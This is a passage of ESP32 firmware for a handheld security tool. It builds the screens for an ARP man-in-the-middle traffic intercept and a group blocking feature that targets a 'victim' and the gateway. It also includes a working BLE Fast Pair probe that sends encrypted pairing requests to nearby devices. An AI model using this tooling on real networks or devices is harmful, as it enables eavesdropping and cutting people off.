    lv_obj_set_style_text_font(grp_lbl_scan_info, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(grp_lbl_scan_info, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_pos(grp_lbl_scan_info, 12, SAFE_TOP + 38);

    lv_obj_t* btn_all = lv_button_create(grp_overlay);
    lv_obj_set_size(btn_all, 75, 30);
    lv_obj_set_pos(btn_all, 12, SAFE_TOP + 60);
    lv_obj_set_style_bg_color(btn_all, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_all, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_style_border_width(btn_all, 1, 0);
    lv_obj_set_style_radius(btn_all, 4, 0);
    lv_obj_add_event_cb(btn_all, grp_toggle_all_cb, LV_EVENT_CLICKED, (void*)(intptr_t)1);
    lv_obj_t* la = lv_label_create(btn_all);
    lv_label_set_text(la, "ALL");
    lv_obj_set_style_text_color(la, lv_color_hex(0x00FFFF), 0);
    lv_obj_center(la);

    lv_obj_t* btn_none = lv_button_create(grp_overlay);
    lv_obj_set_size(btn_none, 75, 30);
    lv_obj_set_pos(btn_none, 95, SAFE_TOP + 60);
    lv_obj_set_style_bg_color(btn_none, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_none, D, 0);
    lv_obj_set_style_border_width(btn_none, 1, 0);
    lv_obj_set_style_radius(btn_none, 4, 0);
    lv_obj_add_event_cb(btn_none, grp_toggle_all_cb, LV_EVENT_CLICKED, (void*)(intptr_t)0);
    lv_obj_t* ln = lv_label_create(btn_none);
    lv_label_set_text(ln, "NONE");
    lv_obj_set_style_text_color(ln, D, 0);
    lv_obj_center(ln);

    lv_obj_t* btn_scan = lv_button_create(grp_overlay);
    lv_obj_set_size(btn_scan, 110, 30);
    lv_obj_set_pos(btn_scan, 180, SAFE_TOP + 60);
    lv_obj_set_style_bg_color(btn_scan, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_scan, G, 0);
    lv_obj_set_style_border_width(btn_scan, 1, 0);
    lv_obj_set_style_radius(btn_scan, 4, 0);
    lv_obj_add_event_cb(btn_scan, grp_rescan_cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_t* ls = lv_label_create(btn_scan);
    lv_label_set_text(ls, LV_SYMBOL_REFRESH " RE-SCAN");
    lv_obj_set_style_text_color(ls, G, 0);
    lv_obj_center(ls);

    grp_list_panel = lv_list_create(grp_overlay);
    lv_obj_set_size(grp_list_panel, 390, 300);
    lv_obj_set_pos(grp_list_panel, 10, SAFE_TOP + 96);
    lv_obj_set_style_bg_color(grp_list_panel, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(grp_list_panel, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_style_border_width(grp_list_panel, 1, 0);
    lv_obj_set_style_radius(grp_list_panel, 6, 0);
    lv_obj_set_style_pad_all(grp_list_panel, 3, 0);
    lv_obj_set_style_pad_row(grp_list_panel, 2, 0);

    bool is_active = recon_is_arp_block_grp_active();
    grp_btn_toggle = lv_button_create(grp_overlay);
    lv_obj_set_size(grp_btn_toggle, 390, 44);
    lv_obj_set_pos(grp_btn_toggle, 10, SAFE_TOP + 406);
    lv_obj_set_style_bg_color(grp_btn_toggle, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(grp_btn_toggle,
        is_active ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    lv_obj_set_style_border_width(grp_btn_toggle, 2, 0);
    lv_obj_set_style_radius(grp_btn_toggle, 8, 0);
    lv_obj_add_event_cb(grp_btn_toggle, grp_toggle_block_cb, LV_EVENT_CLICKED, nullptr);

    grp_lbl_toggle = lv_label_create(grp_btn_toggle);
    lv_label_set_text(grp_lbl_toggle, is_active ? "[ STOP GROUP BLOCK ]" : "[ START GROUP BLOCK ]");
    lv_obj_set_style_text_font(grp_lbl_toggle, &lv_font_montserrat_16, 0);
    lv_obj_set_style_text_color(grp_lbl_toggle,
        is_active ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    lv_obj_center(grp_lbl_toggle);
#endif

    grp_overlay_refresh_list();

    grp_update_timer = lv_timer_create(grp_timer_cb, 500, nullptr);

    recon_request_arp_scan();
    grp_scan_triggered = true;
}

static void mitm_block_grp_cb(lv_event_t* e) {
    (void)e;
    haptic_click();
    open_dedicated_group_block_overlay();
}

static void mitm_open_overlay(const char* vic_ip, const char* vic_mac,
                               const char* gw_ip,  const char* gw_mac) {
    mitm_destroy_overlay();

    strncpy(mitm_victim_ip,  vic_ip,  sizeof(mitm_victim_ip)  - 1);
    strncpy(mitm_victim_mac, vic_mac, sizeof(mitm_victim_mac) - 1);
    strncpy(mitm_gw_ip,      gw_ip,  sizeof(mitm_gw_ip)      - 1);
    strncpy(mitm_gw_mac,     gw_mac, sizeof(mitm_gw_mac)     - 1);
    strncpy(mitm_log_buf, "AWAITING TRAFFIC...\n", sizeof(mitm_log_buf) - 1);

    mitm_overlay = lv_obj_create(scr);
    lv_obj_remove_style_all(mitm_overlay);
    lv_obj_set_size(mitm_overlay, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_pos(mitm_overlay, 0, 0);
    lv_obj_set_style_bg_color(mitm_overlay, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(mitm_overlay, LV_OPA_COVER, 0);
    lv_obj_clear_flag(mitm_overlay, LV_OBJ_FLAG_SCROLLABLE);

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t* lbl_title = lv_label_create(mitm_overlay);
    lv_label_set_text(lbl_title, "[ ARP MITM ]");
    lv_obj_set_style_text_font(lbl_title, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(lbl_title, lv_color_hex(0xFF3300), 0);
    lv_obj_set_pos(lbl_title, 4, 4);

    lv_obj_t* btn_close = tembed_make_btn(mitm_overlay, 52, 18, "CLOSE", mitm_close_cb);
    lv_obj_set_pos(btn_close, 264, 2);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_close, 0), &tembed_font_bold_12, 0);

    char vic_buf[80], gw_buf[80];
    snprintf(vic_buf, sizeof(vic_buf), LV_SYMBOL_WARNING " V: %s [%s]", vic_ip, vic_mac);
    snprintf(gw_buf,  sizeof(gw_buf),  LV_SYMBOL_RIGHT   " G: %s [%s]", gw_ip,  gw_mac);

    mitm_lbl_victim = lv_label_create(mitm_overlay);
    lv_label_set_text(mitm_lbl_victim, vic_buf);
    lv_obj_set_width(mitm_lbl_victim, 312);
    lv_label_set_long_mode(mitm_lbl_victim, LV_LABEL_LONG_CLIP);
    lv_obj_set_style_text_font(mitm_lbl_victim, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(mitm_lbl_victim, lv_color_hex(0xFF9900), 0);
    lv_obj_set_pos(mitm_lbl_victim, 4, 21);

    mitm_lbl_gw = lv_label_create(mitm_overlay);
    lv_label_set_text(mitm_lbl_gw, gw_buf);
    lv_obj_set_width(mitm_lbl_gw, 312);
    lv_label_set_long_mode(mitm_lbl_gw, LV_LABEL_LONG_CLIP);
    lv_obj_set_style_text_font(mitm_lbl_gw, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(mitm_lbl_gw, G, 0);
    lv_obj_set_pos(mitm_lbl_gw, 4, 33);

    lv_obj_t* stats_panel = lv_obj_create(mitm_overlay);
    lv_obj_set_size(stats_panel, 152, 48);
    lv_obj_set_pos(stats_panel, 4, 46);
    lv_obj_set_style_bg_color(stats_panel, lv_color_hex(0x0A0A0A), 0);
    lv_obj_set_style_bg_opa(stats_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(stats_panel, lv_color_hex(0x333333), 0);
    lv_obj_set_style_border_width(stats_panel, 1, 0);
    lv_obj_set_style_radius(stats_panel, 4, 0);
    lv_obj_set_style_pad_all(stats_panel, 2, 0);
    lv_obj_clear_flag(stats_panel, LV_OBJ_FLAG_SCROLLABLE);

    mitm_lbl_stats = lv_label_create(stats_panel);
    lv_label_set_text(mitm_lbl_stats, "PKT:0  0.0KB\nTX:0  00:00:00\nFILE: ---");
    lv_obj_set_style_text_font(mitm_lbl_stats, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(mitm_lbl_stats, G, 0);
    lv_obj_set_pos(mitm_lbl_stats, 2, 2);

    mitm_btn_startstop = tembed_make_btn(mitm_overlay, 76, 22, "START", mitm_startstop_cb);
    lv_obj_set_pos(mitm_btn_startstop, 160, 46);
    mitm_lbl_btn = lv_obj_get_child(mitm_btn_startstop, 0);
    lv_obj_set_style_text_font(mitm_lbl_btn, &tembed_font_bold_12, 0);

    mitm_btn_block = tembed_make_btn(mitm_overlay, 76, 22, "BLOCK", mitm_block_cb);
    lv_obj_set_pos(mitm_btn_block, 240, 46);
    lv_obj_set_style_border_color(mitm_btn_block, lv_color_hex(0xFF9900), 0);
    mitm_lbl_block = lv_obj_get_child(mitm_btn_block, 0);
    lv_obj_set_style_text_font(mitm_lbl_block, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(mitm_lbl_block, lv_color_hex(0xFF9900), 0);

    mitm_btn_block_grp = tembed_make_btn(mitm_overlay, 156, 22,
        recon_is_arp_block_grp_active() ? "GRP: ON" : "BLOCK GRP", mitm_block_grp_cb);
    lv_obj_set_pos(mitm_btn_block_grp, 160, 72);
    lv_obj_set_style_border_color(mitm_btn_block_grp, lv_color_hex(0x00FFFF), 0);
    mitm_lbl_block_grp = lv_obj_get_child(mitm_btn_block_grp, 0);
    lv_obj_set_style_text_font(mitm_lbl_block_grp, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(mitm_lbl_block_grp,
        recon_is_arp_block_grp_active() ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);

    lv_obj_t* log_panel = lv_obj_create(mitm_overlay);
    lv_obj_set_size(log_panel, 312, 66);
    lv_obj_set_pos(log_panel, 4, 98);
    lv_obj_set_style_bg_color(log_panel, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(log_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(log_panel, D, 0);
    lv_obj_set_style_border_width(log_panel, 1, 0);
    lv_obj_set_style_pad_all(log_panel, 3, 0);
    lv_obj_set_scrollbar_mode(log_panel, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_set_scroll_dir(log_panel, LV_DIR_VER);

    mitm_lbl_log = lv_label_create(log_panel);
    lv_obj_set_width(mitm_lbl_log, 302);
    lv_label_set_long_mode(mitm_lbl_log, LV_LABEL_LONG_WRAP);
    lv_label_set_text(mitm_lbl_log, mitm_log_buf);
    lv_obj_set_style_text_font(mitm_lbl_log, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(mitm_lbl_log, G, 0);
    tembed_focus_obj(mitm_btn_startstop);
#else
    lv_obj_t* lbl_title = lv_label_create(mitm_overlay);
    lv_label_set_text(lbl_title, "[ ARP MITM INTERCEPT ]");
    lv_obj_set_style_text_font(lbl_title, &lv_font_montserrat_18, 0);
    lv_obj_set_style_text_color(lbl_title, lv_color_hex(0xFF3300), 0);
    lv_obj_align(lbl_title, LV_ALIGN_TOP_MID, -45, SAFE_TOP + 8);

    lv_obj_t* btn_close = lv_button_create(mitm_overlay);
    lv_obj_set_size(btn_close, 80, 36);
    lv_obj_set_pos(btn_close, 410 - SAFE_RIGHT - 80, SAFE_TOP + 2);
    lv_obj_set_style_bg_color(btn_close, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(btn_close, G, 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 8, 0);
    lv_obj_add_event_cb(btn_close, mitm_close_cb, LV_EVENT_CLICKED, nullptr);
    lv_obj_t* lbl_close = lv_label_create(btn_close);
    lv_label_set_text(lbl_close, "CLOSE");
    lv_obj_set_style_text_color(lbl_close, G, 0);
    lv_obj_set_style_text_font(lbl_close, &lv_font_montserrat_14, 0);
    lv_obj_center(lbl_close);

    static lv_point_precise_t sep1_pts[2] = {{10, 58}, {400, 58}};
    lv_obj_t* sep1 = lv_line_create(mitm_overlay);
    lv_line_set_points(sep1, sep1_pts, 2);
    lv_obj_set_style_line_color(sep1, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_line_width(sep1, 1, 0);
    lv_obj_set_style_line_opa(sep1, 120, 0);

    char vic_buf[80], gw_buf[80];
    snprintf(vic_buf, sizeof(vic_buf), LV_SYMBOL_WARNING " VICTIM: %s  [%s]", vic_ip, vic_mac);
    snprintf(gw_buf,  sizeof(gw_buf),  LV_SYMBOL_RIGHT   " GATEWAY: %s  [%s]", gw_ip,  gw_mac);

    mitm_lbl_victim = lv_label_create(mitm_overlay);
    lv_label_set_text(mitm_lbl_victim, vic_buf);
    lv_obj_set_style_text_font(mitm_lbl_victim, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(mitm_lbl_victim, lv_color_hex(0xFF9900), 0);
    lv_obj_set_pos(mitm_lbl_victim, 10, 65);

    mitm_lbl_gw = lv_label_create(mitm_overlay);
    lv_label_set_text(mitm_lbl_gw, gw_buf);
    lv_obj_set_style_text_font(mitm_lbl_gw, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(mitm_lbl_gw, G, 0);
    lv_obj_set_pos(mitm_lbl_gw, 10, 85);

    lv_obj_t* stats_panel = lv_obj_create(mitm_overlay);
    lv_obj_set_size(stats_panel, 390, 72);
    lv_obj_set_pos(stats_panel, 10, 110);
    lv_obj_set_style_bg_color(stats_panel, lv_color_hex(0x0A0A0A), 0);
    lv_obj_set_style_bg_opa(stats_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(stats_panel, lv_color_hex(0x333333), 0);
    lv_obj_set_style_border_width(stats_panel, 1, 0);
    lv_obj_set_style_radius(stats_panel, 4, 0);
    lv_obj_clear_flag(stats_panel, LV_OBJ_FLAG_SCROLLABLE);

    mitm_lbl_stats = lv_label_create(stats_panel);
    lv_label_set_text(mitm_lbl_stats, "PKT: 0   SIZE: 0.0 KB\nARP TX: 0   TIME: 00:00:00\nFILE: ---");
    lv_obj_set_style_text_font(mitm_lbl_stats, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(mitm_lbl_stats, G, 0);
    lv_obj_set_pos(mitm_lbl_stats, 6, 4);

    mitm_btn_startstop = lv_button_create(mitm_overlay);
    lv_obj_set_size(mitm_btn_startstop, 185, 44);
    lv_obj_set_pos(mitm_btn_startstop, 15, 190);
    lv_obj_set_style_bg_color(mitm_btn_startstop, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(mitm_btn_startstop, G, 0);
    lv_obj_set_style_border_width(mitm_btn_startstop, 2, 0);
    lv_obj_set_style_radius(mitm_btn_startstop, 6, 0);
    lv_obj_add_event_cb(mitm_btn_startstop, mitm_startstop_cb, LV_EVENT_CLICKED, nullptr);

    mitm_lbl_btn = lv_label_create(mitm_btn_startstop);
    lv_label_set_text(mitm_lbl_btn, "START MITM");
    lv_obj_set_style_text_font(mitm_lbl_btn, &lv_font_montserrat_16, 0);
    lv_obj_set_style_text_color(mitm_lbl_btn, G, 0);
    lv_obj_center(mitm_lbl_btn);

    mitm_btn_block = lv_button_create(mitm_overlay);
    lv_obj_set_size(mitm_btn_block, 185, 44);
    lv_obj_set_pos(mitm_btn_block, 210, 190);
    lv_obj_set_style_bg_color(mitm_btn_block, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(mitm_btn_block, lv_color_hex(0xFF9900), 0);
    lv_obj_set_style_border_width(mitm_btn_block, 2, 0);
    lv_obj_set_style_radius(mitm_btn_block, 6, 0);
    lv_obj_add_event_cb(mitm_btn_block, mitm_block_cb, LV_EVENT_CLICKED, nullptr);

    mitm_lbl_block = lv_label_create(mitm_btn_block);
    lv_label_set_text(mitm_lbl_block, "BLOCK CONN.");
    lv_obj_set_style_text_font(mitm_lbl_block, &lv_font_montserrat_16, 0);
    lv_obj_set_style_text_color(mitm_lbl_block, lv_color_hex(0xFF9900), 0);
    lv_obj_center(mitm_lbl_block);

    mitm_btn_block_grp = lv_button_create(mitm_overlay);
    lv_obj_set_size(mitm_btn_block_grp, 380, 40);
    lv_obj_set_pos(mitm_btn_block_grp, 15, 238);
    lv_obj_set_style_bg_color(mitm_btn_block_grp, lv_color_hex(0x000000), 0);
    lv_obj_set_style_border_color(mitm_btn_block_grp, lv_color_hex(0x00FFFF), 0);
    lv_obj_set_style_border_width(mitm_btn_block_grp, 2, 0);
    lv_obj_set_style_radius(mitm_btn_block_grp, 6, 0);
    lv_obj_add_event_cb(mitm_btn_block_grp, mitm_block_grp_cb, LV_EVENT_CLICKED, nullptr);

    mitm_lbl_block_grp = lv_label_create(mitm_btn_block_grp);
    lv_label_set_text(mitm_lbl_block_grp, recon_is_arp_block_grp_active() ? "GRP: ON" : "BLOCK GRP");
    lv_obj_set_style_text_font(mitm_lbl_block_grp, &lv_font_montserrat_16, 0);
    lv_obj_set_style_text_color(mitm_lbl_block_grp,
        recon_is_arp_block_grp_active() ? lv_color_hex(0xFF3300) : lv_color_hex(0x00FFFF), 0);
    lv_obj_center(mitm_lbl_block_grp);

    static lv_point_precise_t sep2_pts[2] = {{10, 284}, {400, 284}};
    lv_obj_t* sep2 = lv_line_create(mitm_overlay);
    lv_line_set_points(sep2, sep2_pts, 2);
    lv_obj_set_style_line_color(sep2, D, 0);
    lv_obj_set_style_line_width(sep2, 1, 0);

    lv_obj_t* lbl_log_hdr = lv_label_create(mitm_overlay);
    lv_label_set_text(lbl_log_hdr, "[ INTERCEPTED TRAFFIC ]");
    lv_obj_set_style_text_font(lbl_log_hdr, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(lbl_log_hdr, D, 0);
    lv_obj_set_pos(lbl_log_hdr, 10, 290);

    lv_obj_t* log_panel = lv_obj_create(mitm_overlay);
    lv_obj_set_size(log_panel, 390, 170);
    lv_obj_set_pos(log_panel, 10, 310);
    lv_obj_set_style_bg_color(log_panel, lv_color_hex(0x000000), 0);
    lv_obj_set_style_bg_opa(log_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_width(log_panel, 0, 0);
    lv_obj_set_scrollbar_mode(log_panel, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_set_scroll_dir(log_panel, LV_DIR_VER);

    mitm_lbl_log = lv_label_create(log_panel);
    lv_obj_set_width(mitm_lbl_log, 370);
    lv_obj_set_pos(mitm_lbl_log, 2, 2);
    lv_label_set_long_mode(mitm_lbl_log, LV_LABEL_LONG_WRAP);
    lv_label_set_text(mitm_lbl_log, mitm_log_buf);
    lv_obj_set_style_text_font(mitm_lbl_log, &lv_font_montserrat_14, 0);
    lv_obj_set_style_text_color(mitm_lbl_log, G, 0);
#endif

    mitm_update_timer = lv_timer_create(mitm_update_cb, 800, nullptr);

    recon_request_arp_mitm(vic_ip, vic_mac, gw_ip, gw_mac);
}

static void ip_select_cb(lv_event_t *e) {
    haptic_click();

    const ArpDevice* d = (const ArpDevice*)lv_event_get_user_data(e);
    if (!d) return;

    lv_obj_t* item  = (lv_obj_t*)lv_event_get_target(e);
    lv_obj_t* modal = lv_obj_get_parent(lv_obj_get_parent(item));
    lv_obj_delete(modal);
    if (scr) lv_obj_invalidate(scr);

    IPAddress gw = WiFi.gatewayIP();
    char gw_ip_str[16];
    snprintf(gw_ip_str, sizeof(gw_ip_str), "%d.%d.%d.%d", gw[0], gw[1], gw[2], gw[3]);

    char gw_mac_str[18] = "FF:FF:FF:FF:FF:FF";
    int ac = recon_arp_count();
    for (int i = 0; i < ac; i++) {
        const ArpDevice* dev = recon_get_arp_device(i);
        if (dev && strcmp(dev->ip, gw_ip_str) == 0) {
            strncpy(gw_mac_str, dev->mac, sizeof(gw_mac_str) - 1);
            break;
        }
    }

    mitm_open_overlay(d->ip, d->mac, gw_ip_str, gw_mac_str);
}

static void close_modal_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* btn = (lv_obj_t*)lv_event_get_target(e);
    lv_obj_t* modal = lv_obj_get_parent(lv_obj_get_parent(btn));
    lv_obj_delete(modal);
    if (scr) lv_obj_invalidate(scr);
}

static void rec_btn_cb(lv_event_t *e) {
    (void)e; haptic_click();
    if (audio_rec_is_recording()) {
        audio_rec_stop();
        if (lbl_status) {
            lv_label_set_text(lbl_status, "REC STOPPED");
            lv_obj_set_style_text_color(lbl_status, G, 0);
        }
    } else {
        int idx = 1;
        char path[64];
        while (idx < 1000) {
            snprintf(path, sizeof(path), "/rec/recrd_%d.wav", idx);
            if (!SD.exists(path)) {
                break;
            }
            idx++;
        }

        if (audio_rec_start(path)) {
            if (lbl_status) {
                char status_buf[64];
                snprintf(status_buf, sizeof(status_buf), "REC: recrd_%d.wav", idx);
                lv_label_set_text(lbl_status, status_buf);
                lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF0000), 0);
            }
        } else {
            if (lbl_status) {
                lv_label_set_text(lbl_status, "REC ERROR (NO SD?)");
                lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF0000), 0);
            }
        }
    }
}

#undef G
#include <NimBLEDevice.h>
#include <mbedtls/aes.h>
#define G  lv_color_hex(PIPBOY_GREEN)

#define WHISPER_FP_UUID    0xFE2C
#define WHISPER_KBP_UUID   "fe2c1234-8366-4814-8eb0-01de32100bea"
#define WHISPER_MAX_DEV    20
#define WHISPER_LOG_PATH   "/whisper/audit_log.json"

struct WhisperDevice {
    char name[32];
    char address[18];
    char model_id[8];
    int  rssi;
    bool vulnerable;
};

static WhisperDevice whisper_devs[WHISPER_MAX_DEV];
static int           whisper_dev_count  = 0;
static bool          whisper_scanning   = false;
static lv_obj_t*     whisper_modal      = nullptr;
static lv_obj_t*     whisper_list       = nullptr;
static lv_obj_t*     whisper_log_label  = nullptr;
static lv_obj_t*     whisper_status_lbl = nullptr;

static void whisper_sd_init() {
    if (!SD.exists("/whisper")) SD.mkdir("/whisper");
    if (!SD.exists(WHISPER_LOG_PATH)) {
        File f = SD.open(WHISPER_LOG_PATH, FILE_WRITE);
        if (f) { f.print("["); f.close(); }
    }
}

static void whisper_sd_log(const WhisperDevice& d) {
    File f = SD.open(WHISPER_LOG_PATH, FILE_APPEND);
    if (!f) return;
    char buf[256];
    snprintf(buf, sizeof(buf),
        "{\"name\":\"%s\",\"mac\":\"%s\",\"model_id\":\"%s\","
        "\"rssi\":%d,\"vulnerable\":%s},\n",
        d.name, d.address, d.model_id, d.rssi,
        d.vulnerable ? "true" : "false");
    f.print(buf);
    f.close();
}

static void whisper_append_log(const char* msg) {
    if (!whisper_log_label) return;
    const char* cur = lv_label_get_text(whisper_log_label);
    size_t cur_len = cur ? strlen(cur) : 0;
    size_t msg_len = strlen(msg);
    char* next = (char*)malloc(cur_len + msg_len + 3);
    if (!next) return;
    snprintf(next, cur_len + msg_len + 3, "%s\n%s", cur ? cur : "", msg);
    lv_label_set_text(whisper_log_label, next);
    free(next);
}

static void whisper_test_device(int idx) {
    if (idx < 0 || idx >= whisper_dev_count) return;
    WhisperDevice& dev = whisper_devs[idx];

    char msg[64];
    snprintf(msg, sizeof(msg), "[>] Testing: %s", dev.name);
    whisper_append_log(msg);

    NimBLEClient* pClient = NimBLEDevice::createClient();
    if (!pClient) { whisper_append_log("[-] Client create failed"); return; }
    pClient->setConnectTimeout(8);

    bool connected = false;
    for (int i = 0; i < 3 && !connected; i++) {

        NimBLEAddress addr(std::string(dev.address), BLE_ADDR_PUBLIC);
        if (pClient->connect(addr)) connected = pClient->isConnected();
        if (!connected) delay(500);
    }
    if (!connected) {
        whisper_append_log("[-] Connection failed");
        NimBLEDevice::deleteClient(pClient);
        return;
    }
    whisper_append_log("[+] Connected");

    if (!pClient->discoverAttributes()) {
        whisper_append_log("[-] Attr discovery failed");
        pClient->disconnect();
        NimBLEDevice::deleteClient(pClient);
        return;
    }

    NimBLERemoteService* pSvc = pClient->getService(NimBLEUUID((uint16_t)WHISPER_FP_UUID));
    if (!pSvc) {
        whisper_append_log("[-] FP service not found");
        pClient->disconnect();
        NimBLEDevice::deleteClient(pClient);
        return;
    }
    NimBLERemoteCharacteristic* pChar = pSvc->getCharacteristic(NimBLEUUID(WHISPER_KBP_UUID));
    if (!pChar) {
        whisper_append_log("[-] KBP char not found");
        pClient->disconnect();
        NimBLEDevice::deleteClient(pClient);
        return;
    }
    whisper_append_log("[+] KBP char found");

    uint8_t aesKey[16];
    for (int i = 0; i < 16; i++) aesKey[i] = (uint8_t)esp_random();

    uint8_t raw[16] = {};
    raw[0] = 0x00; raw[1] = 0x00;
    const char* addrStr = dev.address;
    int byteIdx = 0;
    for (int i = 0; addrStr[i] && byteIdx < 6; i++) {
        if (addrStr[i] == ':') continue;
        char hi_c = addrStr[i++];
        char lo_c = addrStr[i];
        uint8_t hi = (hi_c >= 'a') ? hi_c-'a'+10 : (hi_c >= 'A') ? hi_c-'A'+10 : hi_c-'0';
        uint8_t lo = (lo_c >= 'a') ? lo_c-'a'+10 : (lo_c >= 'A') ? lo_c-'A'+10 : lo_c-'0';
        raw[2 + byteIdx++] = (hi << 4) | lo;
    }
    for (int i = 0; i < 8; i++) raw[8+i] = (uint8_t)esp_random();

    mbedtls_aes_context aes;
    mbedtls_aes_init(&aes);
    mbedtls_aes_setkey_enc(&aes, aesKey, 128);
    uint8_t encrypted[16];
    mbedtls_aes_crypt_ecb(&aes, MBEDTLS_AES_ENCRYPT, raw, encrypted);
    mbedtls_aes_free(&aes);

    volatile bool notif = false;
    if (pChar->canNotify()) {
        pChar->subscribe(true,
            [&notif](NimBLERemoteCharacteristic*, uint8_t*, size_t, bool) {
                notif = true;
            });
    }
    pChar->writeValue(encrypted, 16, true);

    uint32_t t = millis();
    while (millis() - t < 5000 && !notif) delay(50);

    dev.vulnerable = notif;
    pClient->disconnect();
    NimBLEDevice::deleteClient(pClient);

    if (notif) {
        whisper_append_log("[!] VULNERABLE -- Notif received!");
        snprintf(msg, sizeof(msg), "VULN: %s", dev.name);
        if (whisper_status_lbl) {
            lv_label_set_text(whisper_status_lbl, msg);
            lv_obj_set_style_text_color(whisper_status_lbl, lv_color_hex(0xFF3300), 0);
        }
    } else {
        whisper_append_log("[OK] SAFE -- No response");
        snprintf(msg, sizeof(msg), "SAFE: %s", dev.name);
        if (whisper_status_lbl) {
            lv_label_set_text(whisper_status_lbl, msg);
            lv_obj_set_style_text_color(whisper_status_lbl, G, 0);
        }
    }
    whisper_sd_log(dev);

    if (whisper_list) {
        lv_obj_t* item = lv_obj_get_child(whisper_list, idx);
        if (item) {
            lv_obj_t* lbl = lv_obj_get_child(item, 0);
            if (lbl)
                lv_obj_set_style_text_color(lbl,
                    notif ? lv_color_hex(0xFF3300) : G, 0);
        }
    }
}

static void whisper_list_item_cb(lv_event_t* e) {
    haptic_click();
    int idx = (int)(intptr_t)lv_event_get_user_data(e);
    whisper_test_device(idx);
}

static void whisper_close_cb(lv_event_t* e) {
    (void)e; haptic_click();
    if (whisper_scanning) {
        NimBLEDevice::getScan()->stop();
        whisper_scanning = false;
    }
    if (whisper_modal) {
        lv_obj_delete(whisper_modal);
        whisper_modal      = nullptr;
        whisper_list       = nullptr;
        whisper_log_label  = nullptr;
        whisper_status_lbl = nullptr;
    }
    whisper_dev_count = 0;
    if (scr) {
        lv_obj_invalidate(scr);
    }
}

class WhisperScanCB : public NimBLEScanCallbacks {
public:
    void onResult(const NimBLEAdvertisedDevice* dev) override {
        if (!dev->isAdvertisingService(NimBLEUUID((uint16_t)WHISPER_FP_UUID))) return;
        if (whisper_dev_count >= WHISPER_MAX_DEV) return;

        WhisperDevice& d = whisper_devs[whisper_dev_count];
        lv_strlcpy(d.name, dev->getName().c_str(), sizeof(d.name));
        if (strlen(d.name) == 0) lv_strlcpy(d.name, "FastPair Dev", sizeof(d.name));
        lv_strlcpy(d.address, dev->getAddress().toString().c_str(), sizeof(d.address));
        d.rssi       = dev->getRSSI();
        d.vulnerable = false;

        if (dev->haveServiceData()) {
            std::string sd = dev->getServiceData(NimBLEUUID((uint16_t)WHISPER_FP_UUID));
            if (sd.length() >= 3)
                snprintf(d.model_id, sizeof(d.model_id), "%02X%02X%02X",
                         (uint8_t)sd[0], (uint8_t)sd[1], (uint8_t)sd[2]);
            else
                lv_strlcpy(d.model_id, "------", sizeof(d.model_id));
        } else {
            lv_strlcpy(d.model_id, "------", sizeof(d.model_id));
        }

        if (whisper_list) {
            int cur_idx = whisper_dev_count;
            lv_obj_t* item = lv_obj_create(whisper_list);
            lv_obj_remove_style_all(item);
#ifdef ARDUINO_T_EMBED_CC1101
            lv_obj_set_size(item, lv_pct(100), 24);
            lv_obj_set_style_pad_all(item, 2, 0);
            tembed_style_focus(item);
#else
            lv_obj_set_size(item, lv_pct(100), 36);
            lv_obj_set_style_pad_all(item, 4, 0);
#endif
            lv_obj_set_style_bg_color(item, lv_color_hex(0x000000), 0);
            lv_obj_set_style_bg_opa(item, LV_OPA_COVER, 0);
            lv_obj_set_style_border_color(item, D, 0);
            lv_obj_set_style_border_width(item, 1, 0);
            lv_obj_add_flag(item, LV_OBJ_FLAG_CLICKABLE);

            char lbl_buf[64];
            snprintf(lbl_buf, sizeof(lbl_buf), "%s [%s] %ddBm",
                     d.name, d.model_id, d.rssi);
            lv_obj_t* lbl = lv_label_create(item);
            lv_label_set_text(lbl, lbl_buf);
            lv_obj_set_style_text_color(lbl, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
            lv_obj_set_style_text_font(lbl, &tembed_font_bold_12, 0);
#else
            lv_obj_set_style_text_font(lbl, &lv_font_montserrat_14, 0);
#endif
            lv_obj_align(lbl, LV_ALIGN_LEFT_MID, 0, 0);
            lv_obj_add_event_cb(item, whisper_list_item_cb, LV_EVENT_CLICKED,
                                (void*)(intptr_t)cur_idx);
